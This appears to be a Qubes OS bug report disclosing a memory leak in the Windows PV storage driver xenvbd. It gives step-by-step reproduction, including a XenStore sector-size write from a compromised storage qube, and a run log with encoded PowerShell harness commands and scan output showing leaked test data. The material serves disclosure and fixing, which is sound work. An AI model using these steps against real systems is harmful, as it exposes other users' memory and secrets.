### Qubes OS release

Qubes OS 4.3.2 with Qubes Windows Tools 4.3.0-1 (xenvbd version <version>)

### Brief summary

A compromised qube can receive unrelated memory of a Windows qube to which it provides a block device. It controls its own XenStore backend entry for the disk, so it only has to raise the sector size there while the disk is attached. In affected setups, a Windows qube runs xenvbd, the storage driver that Qubes Windows Tools installs, and uses a block device from another qube. An example is a USB drive from `sys-usb`, attached with `qvm-block` or the Devices Widget. I reproduced this on Windows 11 with Qubes Windows Tools 4.3.0-1. One 4 KiB write reached the qube that provides the disk as 32 KiB, and one of the seven extra pages held data of another Windows process.

### Steps to reproduce

Use two throwaway qubes, because the test sends parts of the Windows qube's memory to the other qube, and the script in the proof folder recreates `disk.img` there.

1. Install Qubes Windows Tools 4.3.0-1 in a Windows 11 qube, here `win11`. Create an app qube `storage` from `fedora-44-xfce`.
2. In `storage`, create a zero-filled image with `truncate -s 128M disk.img`. Make it a loop device with `sudo losetup -f --show disk.img`, which prints a path such as `/dev/loop0`.
3. In dom0, attach the device with `qvm-block attach win11 storage:loop0`, using the name without `/dev/`.
4. In `win11`, optionally start a process that keeps writing a marked buffer to `C:`, so that you can recognize its pages later.
5. In `win11`, as an administrator, open the new disk raw and unbuffered (for example `\\.\PhysicalDrive1`), write 512 bytes from a page-aligned buffer at offset 51200 and keep the handle open.
6. In dom0, get the domain ID of `win11` with `sudo xl domid win11`. Then get the device ID with `sudo xenstore-list /local/domain/$(sudo xl domid storage)/backend/vbd/<that ID>`.
7. In `storage`, raise the sector size with `sudo xenstore-write backend/vbd/<win11 domain ID>/<device ID>/sector-size 4096`.
8. In `win11`, a few seconds after step 7, write 4096 bytes of non-zero data from the same buffer at offset 1 MiB through the same handle.
9. In `storage`, run `sync`, then read 4 KiB of the image at offset 1 MiB and 32 KiB at offset 8 MiB.

The proof folder has the programs for steps 4, 5, 8 and 9, a script that runs steps 2 to 9 against an existing Windows qube, and the complete logs: PROOF_URL

### Expected behavior

The write in step 8 either puts its 4096 bytes at offset 1 MiB or fails, and the range at 8 MiB stays zero.

### Actual behavior

Step 8 reports success, but the range at offset 1 MiB stays zero. The image instead holds those 4096 bytes at 8 MiB, followed by seven more pages of the Windows qube's memory. In my run with the shipped driver, the scan of the image printed:

```text
REGION W1PAGE-unshifted(lba512=2048) off=0x100000 len=4096 nonzero=0 trigger_bytes=0 other_nonzero=0 victim_secret_hits=0
REGION W1PAGE-shifted-x8(lba512=2048) off=0x800000 len=32768 nonzero=24591 trigger_bytes=4096 other_nonzero=20495 victim_secret_hits=64
  page+0x00000 nonzero=4096 trigger_bytes=4096 other_nonzero=0 victim_secret_hits=0
  page+0x01000 nonzero=4096 trigger_bytes=0 other_nonzero=4096 victim_secret_hits=64
```

`trigger_bytes` counts the bytes that the test wrote, and `other_nonzero` every other non-zero byte. `victim_secret_hits` counts the 64-byte lines of the marked buffer from step 4. In this run one of the seven extra pages matched the marked buffer. What the extra pages held varied between runs.

### Additional information

Until a fixed driver ships, don't attach block devices from less trusted qubes to Windows qubes.

The bug is in the Windows PV storage driver xenvbd. The driver [re-reads the sector size](https://xenbits.xen.org/gitweb/?p=pvdrivers/win/xenvbd.git;a=blob;f=src/xenvbd/frontend.c;hb=df4cd2c55715cbca1e8f5739e346830e5f09d297#l1863) of an attached disk on XenStore watch events, but Windows learns the new size only when it next reads the disk capacity. For a request in the old block size, the driver reads page addresses past the end of its scatter-gather list. Qubes OS builds the shipped driver from xenvbd commit `db1af4dede92`, which `qubes-vmm-xen-windows-pvdrivers` pins. I checked the affected functions at upstream commit `df4cd2c55715` but didn't run that version. The compromised qube has no direct way to choose which pages it gets. In the same test, reads returned data from 8 times the requested offset, but no run showed a change to Windows memory.

I reported the bug upstream at UPSTREAM_ARCHIVE_URL as a normal bug, because `SUPPORT.md` in the Xen tree says that the Windows frontend trusts its backend. The report describes a fix, and a test build that reads the sector size only when the disk connects didn't leak in the same test.

<details><summary>Shipped driver: run log up to the end of the write phase, without two driver version lines</summary>

```text
=== run tag=stock-attack mutate=yes phases=write,read 2026-12-14T19:17:37Z ===
HOST=test-host BOOT_ID=3b9fd373-11cb-4d5b-96c0-b7f82e6a8b4d KSM_RUN=0
release                : 6.18.66-2.qubes.fc41.x86_64
xen_version            : 4.19.6
qubes-core-dom0-4.3.53-1.fc41.noarch
xen-hypervisor-4.19.6-7.fc41.x86_64
package qubes-windows-tools is not installed
IMAGE_READY /home/user/disk.img size=134217728 attacker_regions=20MiB+1MiB,24MiB+1MiB
BACKEND_LOOP=loop0
Microsoft Windows [Version 10.0.26300.9457]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\System32>powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -OutputFormat Text -EncodedCommand JABQAHIAbwBnAHIAZQBzAHMAUAByAGUAZgBlAHIAZQBuAGMAZQA9ACcAUwBpAGwAZQBuAHQAbAB5AEMAbwBuAHQAaQBuAHUAZQAnADsAIABSAGUAbQBvAHYAZQAtAEkAdABlAG0AIABDADoAXABzAGcAdABlAHMAdABcACoALgBsAG8AZwAsAEMAOgBcAHMAZwB0AGUAcwB0AFwAZwBvAC0AKgAsAEMAOgBcAHMAZwB0AGUAcwB0AFwAKgAuAGQAbwBuAGUAIAAtAEUAQQAgAFMAaQBsAGUAbgB0AGwAeQBDAG8AbgB0AGkAbgB1AGUAOwAgAEcAZQB0AC0AQwBoAGkAbABkAEkAdABlAG0AIABDADoAXABXAGkAbgBkAG8AdwBzAFwAUwB5AHMAdABlAG0AMwAyAFwAZAByAGkAdgBlAHIAcwBcAHgAZQBuAHYAYgBkAC4AcwB5AHMALABDADoAXABXAGkAbgBkAG8AdwBzAFwAUwB5AHMAdABlAG0AMwAyAFwAZAByAGkAdgBlAHIAcwBcAHgAZQBuAGIAdQBzAC4AcwB5AHMAIAB8ACAARgBvAHIARQBhAGMAaAAtAE8AYgBqAGUAYwB0ACAAewAgACcARABSAEkAVgBFAFIAIAAnACAAKwAgACQAXwAuAE4AYQBtAGUAIAArACAAJwAgAHYAZQByAD0AJwAgACsAIAAkAF8ALgBWAGUAcgBzAGkAbwBuAEkAbgBmAG8ALgBGAGkAbABlAFYAZQByAHMAaQBvAG4AIAArACAAJwAgAHMAaABhADIANQA2AD0AJwAgACsAIAAoAEcAZQB0AC0ARgBpAGwAZQBIAGEAcwBoACAAJABfAC4ARgB1AGwAbABOAGEAbQBlACkALgBIAGEAcwBoACAAfQA7ACAAJwBPAFMAIAAnACAAKwAgACgARwBlAHQALQBDAGkAbQBJAG4AcwB0AGEAbgBjAGUAIABXAGkAbgAzADIAXwBPAHAAZQByAGEAdABpAG4AZwBTAHkAcwB0AGUAbQApAC4AVgBlAHIAcwBpAG8AbgA7ACAAdgBlAHIAaQBmAGkAZQByAC4AZQB4AGUAIAAvAHEAdQBlAHIAeQBzAGUAdAB0AGkAbgBnAHMAIAB8ACAAUwBlAGwAZQBjAHQALQBTAHQAcgBpAG4AZwAgAC0AUABhAHQAdABlAHIAbgAgACcAVgBlAHIAaQBmAGkAZQByACAARgBsAGEAZwBzAHwAVgBlAHIAaQBmAGkAZQBkACAARAByAGkAdgBlAHIAcwB8AE4AbwAgAGQAcgBpAHYAZQByAHMAJwAgAC0AQwBvAG4AdABlAHgAdAAgADAALAAyACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcA& exit
```

Lines 14 and 15 of the log are left out here. They report `xenvbd.sys` version <version> with sha256 `AB8487BFF3C339663AA872E67FE8095DA8BE33470AC5C8D76610951452286613` and `xenbus.sys` version <version> with sha256 `8ED6F6AF079225837B1328DCED3048864D2D656D8BA2E44690B63F915E5E0BFB`. Line 7 comes from dom0, which doesn't have the Qubes Windows Tools package: `win11` got the tools from the ISO in that package. The script also fills two regions of the image for the read test and runs three more writes than the steps above. Here and in the published log, a marker replaces each sample of unrelated guest memory in the scan output.

```text
OS 10.0.26300

> Verifier Flags: 0x00000000
  
    Standard Flags:
>   Verified Drivers:
  
      None



WINID=414 BLKID=398 DEVID=51840 sector-size=512 sectors=262144 state=4
WINDOWS_DISK_NUMBER=3
Microsoft Windows [Version 10.0.26300.9457]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\System32>powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -OutputFormat Text -EncodedCommand JABQAHIAbwBnAHIAZQBzAHMAUAByAGUAZgBlAHIAZQBuAGMAZQA9ACcAUwBpAGwAZQBuAHQAbAB5AEMAbwBuAHQAaQBuAHUAZQAnADsAIABHAGUAdAAtAEQAaQBzAGsAIAAtAE4AdQBtAGIAZQByACAAMwAgAHwAIABGAG8AcgBtAGEAdAAtAEwAaQBzAHQAIABOAHUAbQBiAGUAcgAsAEYAcgBpAGUAbgBkAGwAeQBOAGEAbQBlACwAUwBpAHoAZQAsAEwAbwBnAGkAYwBhAGwAUwBlAGMAdABvAHIAUwBpAHoAZQAsAFAAaAB5AHMAaQBjAGEAbABTAGUAYwB0AG8AcgBTAGkAegBlACwAUABhAHIAdABpAHQAaQBvAG4AUwB0AHkAbABlACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcA& exit


Number             : 3
FriendlyName       : XENSRC PVDISK
Size               : 134217728
LogicalSectorSize  : 512
PhysicalSectorSize : 512
PartitionStyle     : RAW




Microsoft Windows [Version 10.0.26300.9457]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\System32>powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -OutputFormat Text -EncodedCommand JABQAHIAbwBnAHIAZQBzAHMAUAByAGUAZgBlAHIAZQBuAGMAZQA9ACcAUwBpAGwAZQBuAHQAbAB5AEMAbwBuAHQAaQBuAHUAZQAnADsAIAAmACAAQwA6AFwAcwBnAHQAZQBzAHQAXAB0AGEAcwBrAC4AcABzADEAIAAtAE4AYQBtAGUAIABzAGcAdABlAHMAdAAtAHYAaQBjAHQAaQBtACAALQBTAGMAcgBpAHAAdAAgAEMAOgBcAHMAZwB0AGUAcwB0AFwAdgBpAGMAdABpAG0ALgBwAHMAMQAgAC0AQQByAGcATABpAG4AZQAgACcALQBNAGkAbgB1AHQAZQBzACAAMgAwACcA& exit
STARTED sgtest-victim
Microsoft Windows [Version 10.0.26300.9457]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\System32>powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -OutputFormat Text -EncodedCommand JABQAHIAbwBnAHIAZQBzAHMAUAByAGUAZgBlAHIAZQBuAGMAZQA9ACcAUwBpAGwAZQBuAHQAbAB5AEMAbwBuAHQAaQBuAHUAZQAnADsAIABHAGUAdAAtAEMAbwBuAHQAZQBuAHQAIABDADoAXABzAGcAdABlAHMAdABcAHYAaQBjAHQAaQBtAC4AbABvAGcA& exit
2026-12-14T19:17:57.9492242Z VICTIM_READY bytes=268435456 pid=824
=== 2026-12-14T19:18:00Z PHASE write ===
Microsoft Windows [Version 10.0.26300.9457]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\System32>powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -OutputFormat Text -EncodedCommand JABQAHIAbwBnAHIAZQBzAHMAUAByAGUAZgBlAHIAZQBuAGMAZQA9ACcAUwBpAGwAZQBuAHQAbAB5AEMAbwBuAHQAaQBuAHUAZQAnADsAIAAmACAAQwA6AFwAcwBnAHQAZQBzAHQAXAB0AGEAcwBrAC4AcABzADEAIAAtAE4AYQBtAGUAIABzAGcAdABlAHMAdAAtAHQAcgBpAGcAZwBlAHIALQB3AHIAaQB0AGUAIAAtAFMAYwByAGkAcAB0ACAAQwA6AFwAcwBnAHQAZQBzAHQAXAB0AHIAaQBnAGcAZQByAC4AcABzADEAIAAtAEEAcgBnAEwAaQBuAGUAIAAnAC0ARABpAHMAawAgADMAIAAtAFAAaABhAHMAZQAgAHcAcgBpAHQAZQAnAA==& exit
STARTED sgtest-trigger-write
--- 2026-12-14T19:18:06Z MUTATION FROM INSIDE THE BACKEND QUBE storage (root) ---
backend-qube=storage user=root
XS_WRITE_OK tool=xenstore-write
DOM0_VIEW /local/domain/398/backend/vbd/414/51840/sector-size=4096
Microsoft Windows [Version 10.0.26300.9457]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\System32>powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -OutputFormat Text -EncodedCommand JABQAHIAbwBnAHIAZQBzAHMAUAByAGUAZgBlAHIAZQBuAGMAZQA9ACcAUwBpAGwAZQBuAHQAbAB5AEMAbwBuAHQAaQBuAHUAZQAnADsAIABOAGUAdwAtAEkAdABlAG0AIAAtAEkAdABlAG0AVAB5AHAAZQAgAEYAaQBsAGUAIAAtAEYAbwByAGMAZQAgAEMAOgBcAHMAZwB0AGUAcwB0AFwAZwBvAC0AdwByAGkAdABlACAAfAAgAE8AdQB0AC0ATgB1AGwAbAA7ACAAJwBHAE8AXwBTAEUAVAAnAA==& exit
GO_SET
TRIGGER_WAIT_RC=0 phase=write alive=yes
win11                               414  4096     4     r-----     238.0
Microsoft Windows [Version 10.0.26300.9457]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\System32>powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -OutputFormat Text -EncodedCommand JABQAHIAbwBnAHIAZQBzAHMAUAByAGUAZgBlAHIAZQBuAGMAZQA9ACcAUwBpAGwAZQBuAHQAbAB5AEMAbwBuAHQAaQBuAHUAZQAnADsAIABHAGUAdAAtAEMAbwBuAHQAZQBuAHQAIABDADoAXABzAGcAdABlAHMAdABcAHQAcgBpAGcAZwBlAHIALQB3AHIAaQB0AGUALgBsAG8AZwA=& exit
2026-12-14T19:18:03.5689903Z OPENED disk=3 phase=write
2026-12-14T19:18:03.5705585Z WRITE tag=BASELINE lba512=100 len=512 bufoff=0x0 ok=True written=512 err=0
2026-12-14T19:18:03.5705585Z WAITING_FOR C:\sgtest\go-write
2026-12-14T19:18:10.6605847Z GO
2026-12-14T19:18:10.6605847Z WRITE tag=W1PAGE lba512=2048 len=4096 bufoff=0x0 ok=True written=4096 err=0
2026-12-14T19:18:10.6605847Z WRITE tag=W2SECT_E00 lba512=1024 len=512 bufoff=0xE00 ok=True written=512 err=0
2026-12-14T19:18:10.6605847Z WRITE tag=W3SECT_000 lba512=3072 len=512 bufoff=0x0 ok=True written=512 err=0
2026-12-14T19:18:10.6697180Z WRITE tag=W4FOURPAGES lba512=4096 len=16384 bufoff=0x0 ok=False written=0 err=1117
2026-12-14T19:18:10.6697180Z DONE
Microsoft Windows [Version 10.0.26300.9457]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\System32>powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -OutputFormat Text -EncodedCommand JABQAHIAbwBnAHIAZQBzAHMAUAByAGUAZgBlAHIAZQBuAGMAZQA9ACcAUwBpAGwAZQBuAHQAbAB5AEMAbwBuAHQAaQBuAHUAZQAnADsAIABHAGUAdAAtAEMAbwBuAHQAZQBuAHQAIABDADoAXABzAGcAdABlAHMAdABcAHYAaQBjAHQAaQBtAC4AbABvAGcAIAB8ACAAUwBlAGwAZQBjAHQALQBPAGIAagBlAGMAdAAgAC0ATABhAHMAdAAgADYA& exit
2026-12-14T19:18:00.5111431Z VICTIM_PASS 1 corrupted_lines=0
2026-12-14T19:18:03.7073883Z VICTIM_PASS 2 corrupted_lines=0
2026-12-14T19:18:06.7286547Z VICTIM_PASS 3 corrupted_lines=0
2026-12-14T19:18:09.4991941Z VICTIM_PASS 4 corrupted_lines=0
2026-12-14T19:18:12.2025554Z VICTIM_PASS 5 corrupted_lines=0
2026-12-14T19:18:14.6716716Z VICTIM_PASS 6 corrupted_lines=0
--- 2026-12-14T19:18:17Z BACKEND VIEW OF ITS OWN IMAGE (in storage) ---
IMAGE /home/user/disk.img size=134217728
REGION BASELINE-unshifted(lba512=100) off=0xc800 len=512 nonzero=512 trigger_bytes=512 other_nonzero=0 victim_secret_hits=0
  page+0x00000 nonzero=512 trigger_bytes=512 other_nonzero=0 victim_secret_hits=0
REGION W1PAGE-unshifted(lba512=2048) off=0x100000 len=4096 nonzero=0 trigger_bytes=0 other_nonzero=0 victim_secret_hits=0
REGION W1PAGE-shifted-x8(lba512=2048) off=0x800000 len=32768 nonzero=24591 trigger_bytes=4096 other_nonzero=20495 victim_secret_hits=64
  page+0x00000 nonzero=4096 trigger_bytes=4096 other_nonzero=0 victim_secret_hits=0
  page+0x01000 nonzero=4096 trigger_bytes=0 other_nonzero=4096 victim_secret_hits=64
    first_foreign_byte_at=+0x1000 hex=544553542d56494354494d2d5345435245542d3030303030343139343234302d696e2d616e6f746865722d70726f6365
    ascii=TEST-VICTIM-SECRET-000004194240-in-another-process-memory-01234\nTEST-VICTIM-SECRET-000004194241-
  page+0x02000 nonzero=2632 trigger_bytes=0 other_nonzero=2632 victim_secret_hits=0
    first_foreign_byte_at=+0x2063 hex=[left out: sample of unrelated guest memory]
    ascii=[left out: sample of unrelated guest memory]
  page+0x03000 nonzero=3665 trigger_bytes=0 other_nonzero=3665 victim_secret_hits=0
    first_foreign_byte_at=+0x3000 hex=[left out: sample of unrelated guest memory]
    ascii=[left out: sample of unrelated guest memory]
  page+0x04000 nonzero=1551 trigger_bytes=0 other_nonzero=1551 victim_secret_hits=0
    first_foreign_byte_at=+0x4000 hex=[left out: sample of unrelated guest memory]
    ascii=[left out: sample of unrelated guest memory]
  page+0x05000 nonzero=3065 trigger_bytes=0 other_nonzero=3065 victim_secret_hits=0
    first_foreign_byte_at=+0x5000 hex=[left out: sample of unrelated guest memory]
    ascii=[left out: sample of unrelated guest memory]
  page+0x06000 nonzero=2161 trigger_bytes=0 other_nonzero=2161 victim_secret_hits=0
    first_foreign_byte_at=+0x6000 hex=[left out: sample of unrelated guest memory]
    ascii=[left out: sample of unrelated guest memory]
  page+0x07000 nonzero=3325 trigger_bytes=0 other_nonzero=3325 victim_secret_hits=0
    first_foreign_byte_at=+0x7000 hex=[left out: sample of unrelated guest memory]
    ascii=[left out: sample of unrelated guest memory]
REGION W2SECT_E00-unshifted(lba512=1024) off=0x80000 len=512 nonzero=0 trigger_bytes=0 other_nonzero=0 victim_secret_hits=0
REGION W2SECT_E00-shifted-x8(lba512=1024) off=0x400000 len=4096 nonzero=4096 trigger_bytes=512 other_nonzero=3584 victim_secret_hits=56
  page+0x00000 nonzero=4096 trigger_bytes=512 other_nonzero=3584 victim_secret_hits=56
    first_foreign_byte_at=+0x200 hex=544553542d56494354494d2d5345435245542d3030303030343139343234302d696e2d616e6f746865722d70726f6365
    ascii=TEST-VICTIM-SECRET-000004194240-in-another-process-memory-01234\nTEST-VICTIM-SECRET-000004194241-
REGION W3SECT_000-unshifted(lba512=3072) off=0x180000 len=512 nonzero=0 trigger_bytes=0 other_nonzero=0 victim_secret_hits=0
REGION W3SECT_000-shifted-x8(lba512=3072) off=0xc00000 len=4096 nonzero=4096 trigger_bytes=4096 other_nonzero=0 victim_secret_hits=0
  page+0x00000 nonzero=4096 trigger_bytes=4096 other_nonzero=0 victim_secret_hits=0
REGION W4FOURPAGES-unshifted(lba512=4096) off=0x200000 len=16384 nonzero=0 trigger_bytes=0 other_nonzero=0 victim_secret_hits=0
REGION W4FOURPAGES-shifted-x8(lba512=4096) off=0x1000000 len=131072 nonzero=0 trigger_bytes=0 other_nonzero=0 victim_secret_hits=0
TOTAL victim_secret_hits_in_image=120
  secret_at=0x400200 text='TEST-VICTIM-SECRET-000004194240-in-another-process-memory-01234'
  secret_at=0x400240 text='TEST-VICTIM-SECRET-000004194241-in-another-process-memory-01234'
  secret_at=0x400280 text='TEST-VICTIM-SECRET-000004194242-in-another-process-memory-01234'
  secret_at=0x4002c0 text='TEST-VICTIM-SECRET-000004194243-in-another-process-memory-01234'
  secret_at=0x400300 text='TEST-VICTIM-SECRET-000004194244-in-another-process-memory-01234'
  secret_at=0x400340 text='TEST-VICTIM-SECRET-000004194245-in-another-process-memory-01234'
  secret_at=0x400380 text='TEST-VICTIM-SECRET-000004194246-in-another-process-memory-01234'
  secret_at=0x4003c0 text='TEST-VICTIM-SECRET-000004194247-in-another-process-memory-01234'
  secret_at=0x400400 text='TEST-VICTIM-SECRET-000004194248-in-another-process-memory-01234'
  secret_at=0x400440 text='TEST-VICTIM-SECRET-000004194249-in-another-process-memory-01234'
  secret_at=0x400480 text='TEST-VICTIM-SECRET-000004194250-in-another-process-memory-01234'
  secret_at=0x4004c0 text='TEST-VICTIM-SECRET-000004194251-in-another-process-memory-01234'
```

</details>

Models used: finding by Gemini 4 Carbon and Gemini 4 Neon, verification by Claude Opus 5.5 and Gemini 4 Neon, test programs and test setup by Claude Opus 5.5, reference change and test runs by Claude Fable 5.2, status checks by GPT 6.3 Astra, text by Claude Fable 5.2 and Claude Opus 5.5, review by GPT 6.3 Astra, Gemini 4 Neon, Gemini 4 Carbon and Claude Opus 5.5.
Written with AI assistance.
